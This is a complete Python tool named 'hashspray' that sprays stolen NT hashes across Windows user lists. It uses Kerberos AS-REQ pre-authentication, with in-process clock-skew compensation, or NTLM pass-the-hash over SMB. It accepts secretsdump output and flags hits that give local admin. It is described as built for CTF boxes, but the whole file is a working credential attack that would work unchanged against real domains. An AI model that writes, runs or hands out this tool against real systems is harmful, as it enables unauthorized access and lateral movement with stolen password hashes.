#!/usr/bin/env python3
# hashspray - spray a known NT hash (or a list of hashes) across a list of users
#             to find password/hash reuse on a Windows target.
#
# Built for Windows CTF boxes. Two transports, auto-selected:
#
#   * kerberos : AS-REQ pre-auth against a Domain Controller. For every
#                (user, hash) pair we ask the DC for a TGT; the KDC error code
#                tells us exactly what happened. Clock skew against the DC is
#                measured and transparently compensated for (no root/ntpdate).
#
#   * smb      : NTLM pass-the-hash against SMB (445). Works on standalone /
#                non-domain-joined boxes and against local SAM accounts. Flags
#                whether a hit is local admin (Pwn3d).
#
# auto: if TCP/88 (Kerberos) is open on the target a DC is assumed and kerberos
#       is used; otherwise smb.

import argparse
import contextlib
import datetime
import os
import random
import socket
import sys
import time
import types
from binascii import unhexlify
from concurrent.futures import ThreadPoolExecutor, as_completed

__version__ = "0.1.0"

try:
    from impacket.krb5 import constants
    from impacket.krb5.kerberosv5 import getKerberosTGT, KerberosError
    from impacket.krb5.types import Principal, KerberosTime
    from impacket.krb5 import kerberosv5 as _kv5
    from impacket.smbconnection import SMBConnection, SessionError
except ImportError as exc:  # pragma: no cover
    sys.stderr.write(
        "[!] impacket is required: pip install impacket  (or add the cloned repo to PYTHONPATH)\n"
        "    import error: %s\n" % exc
    )
    sys.exit(2)

import inspect as _inspect

EMPTY_LM = "aad3b435b51404eeaad3b435b51404ee"

# ``timeout`` was added to getKerberosTGT only in recent impacket; stay
# compatible with versions that don't accept it.
_TGT_SUPPORTS_TIMEOUT = "timeout" in _inspect.signature(getKerberosTGT).parameters


def _get_tgt(timeout=None, **kwargs):
    if _TGT_SUPPORTS_TIMEOUT and timeout is not None:
        kwargs["timeout"] = timeout
    return getKerberosTGT(**kwargs)


# ---------------------------------------------------------------------------
# Pretty output
# ---------------------------------------------------------------------------
class C:
    GREEN = "\033[92m"
    RED = "\033[91m"
    YELLOW = "\033[93m"
    BLUE = "\033[94m"
    GREY = "\033[90m"
    BOLD = "\033[1m"
    RESET = "\033[0m"


_USE_COLOR = sys.stdout.isatty()


def _c(text, color):
    return "%s%s%s" % (color, text, C.RESET) if _USE_COLOR else text


def info(msg):
    print("%s %s" % (_c("[*]", C.BLUE), msg))


def good(msg):
    print("%s %s" % (_c("[+]", C.GREEN), msg))


def warn(msg):
    print("%s %s" % (_c("[!]", C.YELLOW), msg))


def bad(msg):
    print("%s %s" % (_c("[-]", C.RED), msg))


# ---------------------------------------------------------------------------
# Result classification (shared by both backends)
# ---------------------------------------------------------------------------
class Outcome:
    VALID = "VALID"                # hash authenticated -> reuse found
    VALID_EXPIRED = "EXPIRED"      # hash correct, password expired (still a hit)
    VALID_RESTRICTED = "RESTRICT"  # hash correct, but logon restricted/denied here
    INVALID = "INVALID"            # wrong hash for this user
    NO_USER = "NO_USER"            # user does not exist
    LOCKED = "LOCKED"              # account disabled / locked
    SKEW = "SKEW"                  # clock skew too great (kerberos)
    ERROR = "ERROR"                # anything else


_HIT_OUTCOMES = (Outcome.VALID, Outcome.VALID_EXPIRED, Outcome.VALID_RESTRICTED)


class Attempt:
    __slots__ = ("user", "nthash", "outcome", "detail", "admin")

    def __init__(self, user, nthash, outcome, detail="", admin=False):
        self.user = user
        self.nthash = nthash
        self.outcome = outcome
        self.detail = detail
        self.admin = admin


# ---------------------------------------------------------------------------
# Kerberos backend
# ---------------------------------------------------------------------------
_KRB_ERR_MAP = {
    constants.ErrorCodes.KDC_ERR_PREAUTH_FAILED.value: Outcome.INVALID,
    constants.ErrorCodes.KDC_ERR_C_PRINCIPAL_UNKNOWN.value: Outcome.NO_USER,
    constants.ErrorCodes.KDC_ERR_CLIENT_REVOKED.value: Outcome.LOCKED,
    constants.ErrorCodes.KDC_ERR_KEY_EXPIRED.value: Outcome.VALID_EXPIRED,
    constants.ErrorCodes.KRB_AP_ERR_SKEW.value: Outcome.SKEW,
}


@contextlib.contextmanager
def clock_offset(seconds):
    """Temporarily shift the clock impacket's Kerberos code reads.

    impacket's kerberosv5 builds every timestamp (req-body till/rtime and the
    encrypted PA-ENC-TIMESTAMP) from its module-level ``datetime.datetime.now``.
    We swap that module reference for a shim whose ``now`` adds ``seconds``, so
    the AS-REQ carries DC-aligned time and we never hit KRB_AP_ERR_SKEW -- all
    without touching the system clock or needing sudo/ntpdate.
    """
    if not seconds:
        yield
        return
    delta = datetime.timedelta(seconds=seconds)
    real_dt = datetime  # the real datetime *module*

    class _ShiftedDateTime(real_dt.datetime):
        @classmethod
        def now(cls, tz=None):
            return real_dt.datetime.now(tz) + delta

    # impacket does `import datetime` and calls datetime.datetime.now(),
    # datetime.timedelta(...), datetime.timezone.utc -- so we swap the whole
    # module reference for a stand-in exposing those three names.
    shim = types.SimpleNamespace(datetime=_ShiftedDateTime,
                                 timedelta=real_dt.timedelta,
                                 timezone=real_dt.timezone)
    original = _kv5.datetime
    _kv5.datetime = shim
    try:
        yield
    finally:
        _kv5.datetime = original


def probe_dc_skew(domain, dc_ip, timeout=5):
    """Return (skew_seconds, dc_time_utc). skew = DC_time - local_time."""
    probe = Principal("hashspray-probe", type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    err_packet = None
    try:
        _get_tgt(clientName=probe, password="", domain=domain.upper(),
                 lmhash=b"", nthash=b"", aesKey=b"", kdcHost=dc_ip, timeout=timeout)
    except KerberosError as e:
        err_packet = e.getErrorPacket()
    except Exception as e:
        raise RuntimeError("could not reach KDC at %s: %s" % (dc_ip, e))

    local = datetime.datetime.now(datetime.timezone.utc).replace(tzinfo=None)
    if err_packet is None:
        return 0.0, local
    stime = KerberosTime.from_asn1(err_packet["stime"])
    try:
        stime = stime.replace(microsecond=int(err_packet["susec"]))
    except Exception:
        pass
    return (stime - local).total_seconds(), stime


def kerberos_attempt(user, nthash_hex, domain, dc_ip, timeout=5):
    # NB: the clock-skew offset is applied once around the whole spray (see
    # main), not here -- the shim mutates a module global and must not be
    # set/restored per attempt while worker threads are running.
    principal = Principal(user, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    try:
        _get_tgt(clientName=principal, password="", domain=domain.upper(),
                 lmhash=b"", nthash=unhexlify(nthash_hex), aesKey=b"",
                 kdcHost=dc_ip, timeout=timeout)
        return Attempt(user, nthash_hex, Outcome.VALID)
    except KerberosError as e:
        outcome = _KRB_ERR_MAP.get(e.getErrorCode(), Outcome.ERROR)
        return Attempt(user, nthash_hex, outcome, e.getErrorString()[0])
    except Exception as e:
        return Attempt(user, nthash_hex, Outcome.ERROR, str(e))


# ---------------------------------------------------------------------------
# SMB backend (NTLM pass-the-hash)
# ---------------------------------------------------------------------------
# Map SMB/NT status strings to outcomes. We match on substrings so we don't
# depend on an exact nt_errors table version.
def _classify_smb_error(msg):
    m = msg.upper()
    if "STATUS_LOGON_FAILURE" in m or "STATUS_WRONG_PASSWORD" in m:
        return Outcome.INVALID
    if "STATUS_NO_SUCH_USER" in m:
        return Outcome.NO_USER
    if "STATUS_ACCOUNT_DISABLED" in m or "STATUS_ACCOUNT_LOCKED_OUT" in m:
        return Outcome.LOCKED
    if "STATUS_PASSWORD_EXPIRED" in m or "STATUS_PASSWORD_MUST_CHANGE" in m:
        return Outcome.VALID_EXPIRED  # hash correct, password simply expired
    if ("STATUS_ACCOUNT_RESTRICTION" in m or "STATUS_LOGON_TYPE_NOT_GRANTED" in m
            or "STATUS_ACCOUNT_EXPIRED" in m or "STATUS_INVALID_LOGON_HOURS" in m
            or "STATUS_INVALID_WORKSTATION" in m):
        return Outcome.VALID_RESTRICTED  # correct creds, but logon not allowed here
    return Outcome.ERROR


def _smb_is_admin(conn):
    """A successful tree connect to ADMIN$ means we are local admin."""
    try:
        tid = conn.connectTree("ADMIN$")
        conn.disconnectTree(tid)
        return True
    except Exception:
        return False


def smb_attempt(user, nthash_hex, domain, target, timeout=5):
    conn = None
    try:
        conn = SMBConnection(target, target, timeout=timeout)
        conn.login(user, "", domain=domain, lmhash=EMPTY_LM, nthash=nthash_hex)
        admin = _smb_is_admin(conn)
        return Attempt(user, nthash_hex, Outcome.VALID, admin=admin)
    except SessionError as e:
        return Attempt(user, nthash_hex, _classify_smb_error(str(e)), str(e))
    except Exception as e:
        return Attempt(user, nthash_hex, Outcome.ERROR, str(e))
    finally:
        if conn is not None:
            try:
                conn.close()
            except Exception:
                pass


# ---------------------------------------------------------------------------
# Transport detection
# ---------------------------------------------------------------------------
def port_open(host, port, timeout=3):
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except OSError:
        return False


# ---------------------------------------------------------------------------
# Input loading
# ---------------------------------------------------------------------------
def load_lines(path):
    out = []
    with open(path, "r", encoding="utf-8", errors="replace") as fh:
        for line in fh:
            line = line.strip()
            if line and not line.startswith("#"):
                out.append(line)
    return out


def normalise_hash(raw):
    """Accept 'nt', 'lm:nt' or 'user:rid:lm:nt:::' (secretsdump) -> 32-hex NT."""
    h = raw.strip().lower()
    if ":" in h:
        parts = [p for p in h.split(":") if p]
        # secretsdump pwdump line: user:rid:lm:nt:::
        h = parts[3] if len(parts) >= 4 and len(parts[3]) == 32 else parts[-1]
    if len(h) != 32 or any(ch not in "0123456789abcdef" for ch in h):
        raise ValueError("not a valid NT hash: %r" % raw)
    return h


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------
def build_parser():
    p = argparse.ArgumentParser(
        prog="hashspray",
        description="Spray a known NT hash (or list of hashes) across a user list "
                    "to find hash/password reuse on a Windows target (Kerberos or SMB).",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""examples:
  # standalone box / local accounts (SMB pass-the-hash, auto-detected)
  hashspray 10.129.164.185 -u users.txt -H 459320e2885c6152b2c356d1dde397de

  # domain controller (Kerberos; clock skew handled automatically)
  hashspray 10.10.10.10 -d corp.local -u users.txt -H <nthash> -o hits.txt

  # -H also accepts a file of hashes (spray many hashes against many users)
  hashspray 10.10.10.10 -d corp.local -H secretsdump.txt -u users.txt -t 10
""",
    )
    p.add_argument("--version", action="version", version="hashspray " + __version__)
    p.add_argument("target",
                   help="target host IP (the DC for kerberos, the box for smb)")
    p.add_argument("-d", "--domain", default="",
                   help="AD domain / realm (required for kerberos; omit for standalone/local)")
    p.add_argument("-m", "--method", choices=["auto", "kerberos", "smb"], default="auto",
                   help="spray transport (default: auto - kerberos if TCP/88 open, else smb)")

    u = p.add_mutually_exclusive_group(required=True)
    u.add_argument("-u", "--users", metavar="FILE", help="file with one username per line")
    u.add_argument("--user", metavar="NAME", help="a single username")

    p.add_argument("-H", "--hash", required=True, metavar="NTHASH|FILE",
                   help="an NT hash (nt or lm:nt), or a path to a file of hashes "
                        "(one per line; nt, lm:nt, or secretsdump pwdump lines)")

    p.add_argument("-o", "--output", metavar="FILE", help="write valid user:hash hits to this file")
    p.add_argument("-t", "--threads", type=int, default=1,
                   help="concurrent attempts (default 1; keep low to avoid lockouts)")
    p.add_argument("--delay", type=float, default=0.0,
                   help="seconds to wait before each attempt (per thread)")
    p.add_argument("--jitter", type=float, default=0.0,
                   help="add up to N random seconds to each delay")
    p.add_argument("--timeout", type=float, default=5.0, help="socket timeout (default 5s)")
    p.add_argument("--stop-on-success", action="store_true",
                   help="stop as soon as the first valid pair is found")

    tg = p.add_argument_group("clock skew (kerberos only)")
    tg.add_argument("--no-time-sync", action="store_true",
                    help="do not compensate for clock skew against the DC")
    tg.add_argument("--skew-threshold", type=float, default=300.0,
                    help="warn when |skew| exceeds this many seconds (default 300)")

    p.add_argument("-v", "--verbose", action="store_true",
                   help="print every attempt, not just hits")
    return p


def main(argv=None):
    args = build_parser().parse_args(argv)

    # ----- users -----
    users = load_lines(args.users) if args.users else [args.user]
    if not users:
        bad("no users to spray")
        return 1

    # ----- hashes: -H is either a literal hash or a path to a file of hashes -----
    try:
        raw = load_lines(args.hash) if os.path.isfile(args.hash) else [args.hash]
        hashes = list(dict.fromkeys(normalise_hash(h) for h in raw))
    except ValueError as e:
        bad(str(e))
        return 1
    if not hashes:
        bad("no hashes to spray")
        return 1

    # ----- method selection -----
    method = args.method
    if method == "auto":
        if port_open(args.target, 88, timeout=args.timeout):
            method = "kerberos"
        else:
            method = "smb"
        info("Auto-selected method: %s" % _c(method, C.BOLD))

    if method == "kerberos" and not args.domain:
        bad("kerberos requires -d/--domain (the realm). "
            "For a standalone box use -m smb (no domain needed).")
        return 1

    info("Target   : %s%s" % (args.target, ("  (domain %s)" % args.domain) if args.domain else ""))
    info("Method   : %s" % method)
    info("Users    : %d   Hashes: %d   Attempts: %d"
         % (len(users), len(hashes), len(users) * len(hashes)))

    # ----- clock skew (kerberos) -----
    offset = 0.0
    if method == "kerberos":
        try:
            skew, dc_time = probe_dc_skew(args.domain, args.target, timeout=args.timeout)
            msg = "Clock skew vs DC: %+.1fs (DC %sZ)" % (skew, dc_time.strftime("%Y-%m-%d %H:%M:%S"))
            if abs(skew) >= args.skew_threshold:
                warn(msg)
                if args.no_time_sync:
                    warn("skew exceeds Kerberos tolerance and --no-time-sync is set; "
                         "auth will likely fail with KRB_AP_ERR_SKEW")
                else:
                    offset = skew
                    good("compensating in-process by %+.1fs (no root / ntpdate needed)" % offset)
            else:
                info(msg)
        except RuntimeError as e:
            bad(str(e))
            return 1

    print()

    # ----- spray -----
    work = [(u, h) for h in hashes for u in users]
    multi_hash = len(hashes) > 1
    hits = []
    stop = {"flag": False}

    def run_one(user, nthash):
        if stop["flag"]:
            return None
        if args.delay or args.jitter:
            time.sleep(args.delay + random.uniform(0, args.jitter))
        if method == "kerberos":
            return kerberos_attempt(user, nthash, args.domain, args.target, args.timeout)
        return smb_attempt(user, nthash, args.domain or ".", args.target, args.timeout)

    def handle(res):
        if res is None:
            return
        label = ("%s (%s..)" % (res.user, res.nthash[:8])) if multi_hash else res.user
        if res.outcome in _HIT_OUTCOMES:
            hits.append(res)
            extra = ""
            if res.outcome == Outcome.VALID_EXPIRED:
                extra = "  (password expired, hash valid)"
            elif res.outcome == Outcome.VALID_RESTRICTED:
                extra = "  (hash valid, logon restricted here)"
            elif res.admin:
                extra = _c("  (Pwn3d! local admin)", C.BOLD)
            good("HIT  %s  ->  %s%s" % (res.user, res.nthash, extra))
            if args.stop_on_success:
                stop["flag"] = True
        elif res.outcome == Outcome.LOCKED:
            warn("LOCKED/DISABLED  %s" % label)
        elif res.outcome == Outcome.SKEW:
            warn("CLOCK SKEW on %s - rerun without --no-time-sync (or 'sudo ntpdate -u %s')"
                 % (label, args.target))
        elif res.outcome == Outcome.NO_USER:
            if args.verbose:
                print("    %s" % _c("[x] no such user: %s" % label, C.GREY))
        elif res.outcome == Outcome.INVALID:
            if args.verbose:
                print("    %s" % _c("[x] invalid: %s" % label, C.GREY))
        else:
            if args.verbose:
                warn("error on %s: %s" % (label, res.detail))

    start = time.time()
    # Apply the Kerberos clock-skew offset once, for the whole spray: the shim
    # mutates a module global, so it must be set before any worker thread runs
    # and torn down only after they all finish (offset is 0 for smb / no skew).
    try:
        with clock_offset(offset):
            if args.threads <= 1:
                for user, nthash in work:
                    if stop["flag"]:
                        break
                    handle(run_one(user, nthash))
            else:
                with ThreadPoolExecutor(max_workers=args.threads) as ex:
                    futures = [ex.submit(run_one, u, h) for u, h in work]
                    for fut in as_completed(futures):
                        handle(fut.result())
    except KeyboardInterrupt:
        print()
        warn("interrupted by user")

    elapsed = time.time() - start

    # ----- summary -----
    print()
    if hits:
        good("%d hit(s) in %.1fs:" % (len(hits), elapsed))
        for r in hits:
            tags = []
            if r.admin:
                tags.append("local admin")
            if r.outcome == Outcome.VALID_EXPIRED:
                tags.append("expired")
            if r.outcome == Outcome.VALID_RESTRICTED:
                tags.append("restricted")
            suffix = ("  [%s]" % ", ".join(tags)) if tags else ""
            print("    %s : %s%s" % (r.user, r.nthash, suffix))
        if args.output:
            with open(args.output, "w", encoding="utf-8") as fh:
                for r in hits:
                    fh.write("%s:%s\n" % (r.user, r.nthash))
            info("saved hits to %s" % args.output)
    else:
        bad("no reuse found (%.1fs)" % elapsed)

    return 0 if hits else 1


if __name__ == "__main__":
    sys.exit(main())
